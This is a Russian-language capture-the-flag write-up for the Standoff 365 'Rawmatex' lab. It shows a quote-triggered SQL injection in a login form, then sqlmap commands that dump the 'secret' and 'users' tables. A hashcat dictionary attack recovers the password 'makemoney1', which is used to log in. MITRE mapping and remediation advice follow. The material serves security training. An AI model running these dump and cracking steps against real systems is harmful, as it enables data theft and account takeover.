# Standoff 365 (Standalone) — Rawmatex

<table>
<tr><td><b>Категория</b></td><td>Web (SQL Injection → Credential Dump → Hash Cracking → Valid Account Access)</td></tr>
<tr><td><b>Легенда</b></td><td>Металлургический комбинат «МеталлиКО» использует портал Rawmatex для управления экспортными поставками, заказами и контролем качества продукции</td></tr>
<tr><td><b>Цель</b></td><td><code>rawmatex.standalone.stf</code> / <code>10.124.249.17</code></td></tr>
<tr><td><b>Класс уязвимости</b></td><td>SQL Injection (boolean-based blind + time-based blind), слабые пароли пользователей</td></tr>
<tr><td><b>CWE</b></td><td>CWE-89, CWE-209, CWE-521</td></tr>
<tr><td><b>Инструменты</b></td><td>Burp Suite, sqlmap, hashcat, словарь rockyou.txt</td></tr>
</table>

---

## Оглавление

1. [Краткое summary](#краткое-summary)
2. [Методология и карта MITRE ATT&CK](#методология-и-карта-mitre-attck)
3. [Разведка и скоуп](#1-разведка-и-скоуп)
4. [Базовое поведение формы логина](#2-базовое-поведение-формы-логина)
5. [Обнаружение SQL Injection](#3-обнаружение-sql-injection)
6. [Эксплуатация через sqlmap](#4-эксплуатация-через-sqlmap)
7. [Дамп таблицы secret и флаг](#5-дамп-таблицы-secret-и-флаг)
8. [Реализация КС. Дамп таблицы users и взлом хэшей](#6-реализация-кс-дамп-таблицы-users-и-взлом-хэшей)
9. [Вход под легитимным пользователем](#7-вход-под-легитимным-пользователем)
10. [Разбор уязвимостей](#разбор-уязвимостей)
11. [Рекомендации по устранению](#рекомендации-по-устранению)
12. [Выводы](#выводы)

---

## Краткое summary

Портал Rawmatex (управление поставками и экспортом для комбината «МеталлиКО») содержит классическую SQL-инъекцию в форме логина — параметр `email` подставляется в SQL-запрос без параметризации. Разница в поведении сервера («Invalid email or password» на обычный неверный пароль против «Internal server error» на одиночную кавычку в `email`) сразу выдала точку инъекции.

Автоматизированная эксплуатация через `sqlmap` подтвердила **boolean-based blind** и **time-based blind** инъекцию на PostgreSQL, позволила перечислить базу данных `public`список из 7 таблиц (`customers`, `documents`, `materials`, `orders`, `secret`, `shipments`, `users`) и выполнить дамп таблицы `secret` с флагом.

Для реализации критического события (КС) дампнули таблицу `users` — из 2 найденных учётных записей хэш пользователя `homer_simpson@rawmatex.ru` взломан через `hashcat` по словарю `rockyou.txt` (`makemoney1`, менее чем за 2 минуты). Легитимный вход с этим паролем и стал реализацией КС. SQL-инъекция в форме логина привела не только к чтению одной конкретной таблицы с флагом, но и к полной компрометации учётных данных и легитимному доступу во внутреннюю систему экспортного документооборота комбината, где и был найден второй флаг.

---

## Методология и карта MITRE ATT&CK

| №   | Шаг                                                                | Тактика (Tactic)           | Техника (Technique)                                                                                   |
| --- | ------------------------------------------------------------------ | -------------------------- | ----------------------------------------------------------------------------------------------------- |
| 1   | Изучение формы логина, снятие baseline-поведения на неверные креды | Reconnaissance (TA0043)    | [T1595.002 — Active Scanning: Vulnerability Scanning](https://attack.mitre.org/techniques/T1595/002/) |
| 2   | Обнаружение SQLi через одиночную кавычку в параметре `email`       | Initial Access (TA0001)    | [T1190 — Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/)               |
| 3   | Автоматизированная эксплуатация blind SQLi через `sqlmap`          | Execution (TA0002)         | [T1190 — Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/)               |
| 4   | Перечисление БД, таблиц, дамп `secret`                             | Collection (TA0009)        | [T1213 — Data from Information Repositories](https://attack.mitre.org/techniques/T1213/)              |
| 5   | Дамп таблицы `users` (email + bcrypt-хэши)                         | Credential Access (TA0006) | [T1552 — Unsecured Credentials](https://attack.mitre.org/techniques/T1552/)                           |
| 6   | Взлом bcrypt-хэша через `hashcat` по словарю                       | Credential Access (TA0006) | [T1110.002 — Brute Force: Password Cracking](https://attack.mitre.org/techniques/T1110/002/)          |
| 7   | Вход в систему под восстановленным паролем                         | Initial Access (TA0001)    | [T1078 — Valid Accounts](https://attack.mitre.org/techniques/T1078/)                                  |
| 8   | Доступ к внутренним документам/заказам/отгрузкам после входа       | Collection (TA0009)        | [T1213 — Data from Information Repositories](https://attack.mitre.org/techniques/T1213/)              |

---

## 1. Разведка и скоуп

**MITRE ATT&CK:** TA0043 Reconnaissance → T1595.002

Скоуп и легенда задания — портал управления поставками и экспортом для комбината «МеталлиКО»:

![Легенда и скоуп задания Rawmatex](images/01-scope-legend.png)

Цель: `rawmatex.standalone.stf` / `10.124.249.17`.

Открываем страницу логина:

![Страница логина RawMatEx|449](images/02-login-page.png)

---

## 2. Базовое поведение формы логина

Сначала снимаем baseline — пробуем заведомо неверные учётные данные (`pablo` / `pablo`) и смотрим на запрос/ответ в Burp:

![Burp: POST /auth/login с неверными кредами → "Invalid email or password"](images/03-wrong-creds-baseline.png)

Сервер корректно обрабатывает некорректные (но синтаксически нормальные) данные — `200 OK` с HTML-блоком `Invalid email or password`.

---

## 3. Обнаружение SQL Injection

**MITRE ATT&CK:** TA0001 Initial Access → T1190

Подставляем одиночную кавычку в поле `email` (`pablo'`):

```
email=pablo'&password=pablo
```

![Burp: та же форма, но в email кавычка → "Internal server error"](images/04-sqli-quote-internal-error.png)

Ответ сервера меняется с ожидаемого «Invalid email or password» на «Internal server error» — разница в поведении между синтаксически корректным и некорректным вводом является классическим индикатором SQL Injection. Кавычка сломала SQL-запрос на бэкенде.

Сохраняем этот запрос из истории в файл для дальнейшей проверки через sqlmap:

![Burp: Save item — сохранение запроса в raw.txt](images/05-burp-save-item.png)

---

## 4. Эксплуатация через sqlmap

**MITRE ATT&CK:** TA0002 Execution → T1190

```bash
sqlmap -r raw.txt --risk=3 --level=3 --batch
```

![sqlmap: старт, тестирование параметра email, подозрение на PostgreSQL](images/06-sqlmap-start-injectable.png)

sqlmap подтверждает уязвимость параметра `email` сразу по двум типам инъекции, бэкенд — PostgreSQL:

![sqlmap: инъекция подтверждена, back-end DBMS PostgreSQL](images/07-sqlmap-injection-confirmed-postgres.png)

Дальнейшие запросы переиспользуют сохранённую sqlmap-сессию (поиск БД):

```bash
sqlmap -r raw.txt --dbs --batch
```

![sqlmap: resuming stored session, testing connection|700](images/08-sqlmap-dbs-resumed.png)

Найдена единственная доступная база — `public` (на PostgreSQL enumeration идёт по схемам, а не по базам, как на MySQL):

![sqlmap: resuming stored session, testing connection|700](images/09-sqlmap-public-db-found.png)

---

## 5. Дамп таблицы secret и флаг

**MITRE ATT&CK:** TA0009 Collection → T1213

```bash
sqlmap -r raw.txt -D public --tables --batch
```

![Команда sqlmap на перечисление таблиц](images/10-sqlmap-tables-command.png)

Перечислены 7 таблиц:

![sqlmap: 7 таблиц, включая secret](images/11-sqlmap-seven-tables.png)

Таблица `secret` — явный кандидат на флаг. Дампим:

```bash
sqlmap -r raw.txt -D public -T secret --dump --batch
```

![sqlmap: дамп таблицы secret, колонки id/flag, значение флага](images/12-sqlmap-dump-secret-flag.png)

Отправляем найденное значение на проверку:

![Hackbase: "+200 баллов. Флаг правильный!"](images/13-hackbase-flag-correct.png)

Флаг принят!

---

## 6. Реализация КС. Дамп таблицы users и взлом хэшей

**MITRE ATT&CK:** TA0006 Credential Access → T1552, T1110.002

Чтобы продемонстрировать реализацию КС (SQLi — не только про чтение одной таблицы с флагом, но и про компрометацию учётных данных всех пользователей системы), дампим `users`:

```bash
sqlmap -r raw.txt -D public -T users --dump --batch
```

![Команда sqlmap на дамп таблицы users](images/14-sqlmap-dump-users-cmd.png)

![users: 2 записи с bcrypt-хэшами](images/15-users-table-bcrypt-hashes.png)

Определяем формат хэша через `hashcat --identify`:

```bash
./hashcat.bin --identify ~/hash.txt
```

![hashcat --identify: mode 3200, bcrypt $2*$, Blowfish (Unix)](images/16-hashcat-identify-bcrypt.png)

Запускаем взлом по словарю `rockyou.txt`:

```bash
./hashcat.bin -m 3200 -a 0 ~/hash.txt ~/rockyou.txt
```

![hashcat: старт, 14 344 391 паролей в словаре](images/17-hashcat-start-rockyou.png)

Менее чем за 2 минуты хэш пользователя `homer_simpson` взломан:

![hashcat: Status Cracked, пароль makemoney1](images/18-hashcat-cracked-makemoney1.png)

```
$2a$10$z8OknjAIXN2xH/rOzACQPehdCjdY3g2eyMCuQS969RuE80a0FRuO6:makemoney1
```

---

## 7. Вход под легитимным пользователем

**MITRE ATT&CK:** TA0001 Initial Access → T1078; TA0009 Collection → T1213

Используем восстановленный пароль для входа через обычную форму логина:

![Форма логина с homer_simpson@rawmatex.ru и восстановленным паролем](images/19-login-as-homer-simpson.png)

Вход успешен — получен доступ к внутренней системе Rawmatex с разделами Documents / Shipments / Orders / Customers:

![Дашборд RawMatEx после успешного входа](images/20-rawmatex-dashboard-access.png)

В одном из документов будет флаг! Критическое событие реализовано!

![Дашборд RawMatEx после успешного входа](images/21-ce-flag-correct.png)

SQL-инъекция в форме логина, таким образом, привела не только к чтению одной конкретной таблицы с флагом, но и к полной компрометации учётных данных и легитимному доступу во внутреннюю систему экспортного документооборота комбината.


---

## Разбор уязвимостей

<table>
<tr><td colspan="2"><b>Уязвимость 1. SQL Injection в форме логина</b></td></tr>
<tr><td><b>CWE</b></td><td><a href="https://cwe.mitre.org/data/definitions/89.html">CWE-89</a> — Improper Neutralization of Special Elements used in an SQL Command</td></tr>
<tr><td><b>Точка входа</b></td><td>POST-параметр <code>email</code> в <code>/auth/login</code></td></tr>
<tr><td><b>Корневая причина</b></td><td>Значение параметра конкатенируется в SQL-запрос без параметризации/подготовленных выражений; эксплуатируется как boolean-based, так и time-based blind инъекцией</td></tr>
<tr><td><b>Серьёзность</b></td><td>Critical</td></tr>

<tr><td colspan="2"><b>Уязвимость 2. Утечка внутренних деталей через сообщение об ошибке</b></td></tr>
<tr><td><b>CWE</b></td><td><a href="https://cwe.mitre.org/data/definitions/209.html">CWE-209</a> — Generation of Error Message Containing Sensitive Information</td></tr>
<tr><td><b>Точка входа</b></td><td>Та же форма логина, любой некорректный синтаксически ввод</td></tr>
<tr><td><b>Корневая причина</b></td><td>Сообщение «Internal server error» отличается от штатного «Invalid email or password» — само по себе это отличие уже достаточно для обнаружения точки инъекции без доступа к исходному коду</td></tr>
<tr><td><b>Серьёзность</b></td><td>Low (усиливает Уязвимость 1)</td></tr>

<tr><td colspan="2"><b>Уязвимость 3. Слабые пароли пользователей</b></td></tr>
<tr><td><b>CWE</b></td><td><a href="https://cwe.mitre.org/data/definitions/521.html">CWE-521</a> — Weak Password Requirements</td></tr>
<tr><td><b>Точка входа</b></td><td>Учётная запись <code>homer_simpson@rawmatex.ru</code></td></tr>
<tr><td><b>Корневая причина</b></td><td>Несмотря на корректное хранение паролей через bcrypt, сам пароль (<code>makemoney1</code>) оказался в словаре <code>rockyou.txt</code> и был взломан менее чем за 2 минуты на одной видеокарте</td></tr>
<tr><td><b>Серьёзность</b></td><td>Medium</td></tr>

<tr><td colspan="2"><b>Итоговая классификация</b></td></tr>
<tr><td><b>OWASP Top 10 (2021)</b></td><td>A03:2021 — Injection</td></tr>
<tr><td><b>Ориентировочный уровень</b></td><td>Critical — неаутентифицированная SQL-инъекция с полным чтением базы данных, включая учётные данные всех пользователей</td></tr>
<tr><td><b>Воздействие</b></td><td>Чтение произвольных данных из БД (флаг, документы, заказы, клиенты), компрометация учётных данных пользователей, легитимный доступ во внутреннюю систему документооборота</td></tr>
</table>

---

## Рекомендации по устранению

1. **Параметризованные запросы/ORM.** Полностью исключить конкатенацию пользовательского ввода в SQL-запросы; использовать подготовленные выражения (`prepared statements`) или ORM с автоматическим экранированием.
2. **Единообразные сообщения об ошибках.** Любая ошибка на стороне сервера (синтаксическая, логическая, SQL) должна возвращать один и тот же общий ответ пользователю («Invalid email or password»/«Something went wrong»), а подробности только в серверные логи, не в тело HTTP-ответа.
3. **WAF/детектирование аномалий.** Повторяющиеся запросы с различными SQL-метасимволами в полях аутентификации — повод для алертинга и временной блокировки IP.
4. **Парольная политика и проверка по словарям утечек.** При регистрации/смене пароля проверять его по спискам скомпрометированных паролей и отклонять пароли из топовых словарей.
5. **Принцип наименьших привилегий для учётки БД веб-приложения.** Даже при успешной SQLi ущерб можно ограничить, если пользователь БД, под которым работает приложение, не имеет прав на чтение системных таблиц/других схем и тем более на запись.
6. **Многофакторная аутентификация** для доступа во внутренние системы документооборота — чтобы компрометация одного лишь пароля не приводила напрямую к входу в систему.

---

## Выводы

Прохождение демонстрирует классический, но от этого не менее критичный путь. Одна неэкранированная точка ввода в форме логина привела к полной компрометации базы данных. Отличие в тексте ошибки сервера («Internal server error» вместо штатного ответа) напрямую указало на точку инъекции, без необходимости в дополнительном анализе кода. Дальнейшая автоматизация через `sqlmap` превратила найденную точку в полноценный канал чтения произвольных данных — от тривиального флага до учётных данных пользователей, один из паролей которых оказался достаточно слабым, чтобы его взломали. Итог цепочки — не просто флаг, а реализация критического события, доступ во внутреннюю систему управления поставками и экспортом.

---

> ⚠️ Материал подготовлен в учебных целях по заданию с платформы Standoff 365. Маппинг на MITRE ATT&CK приведён для иллюстрации методологии и не подразумевает атаку на реальную инфраструктуру.
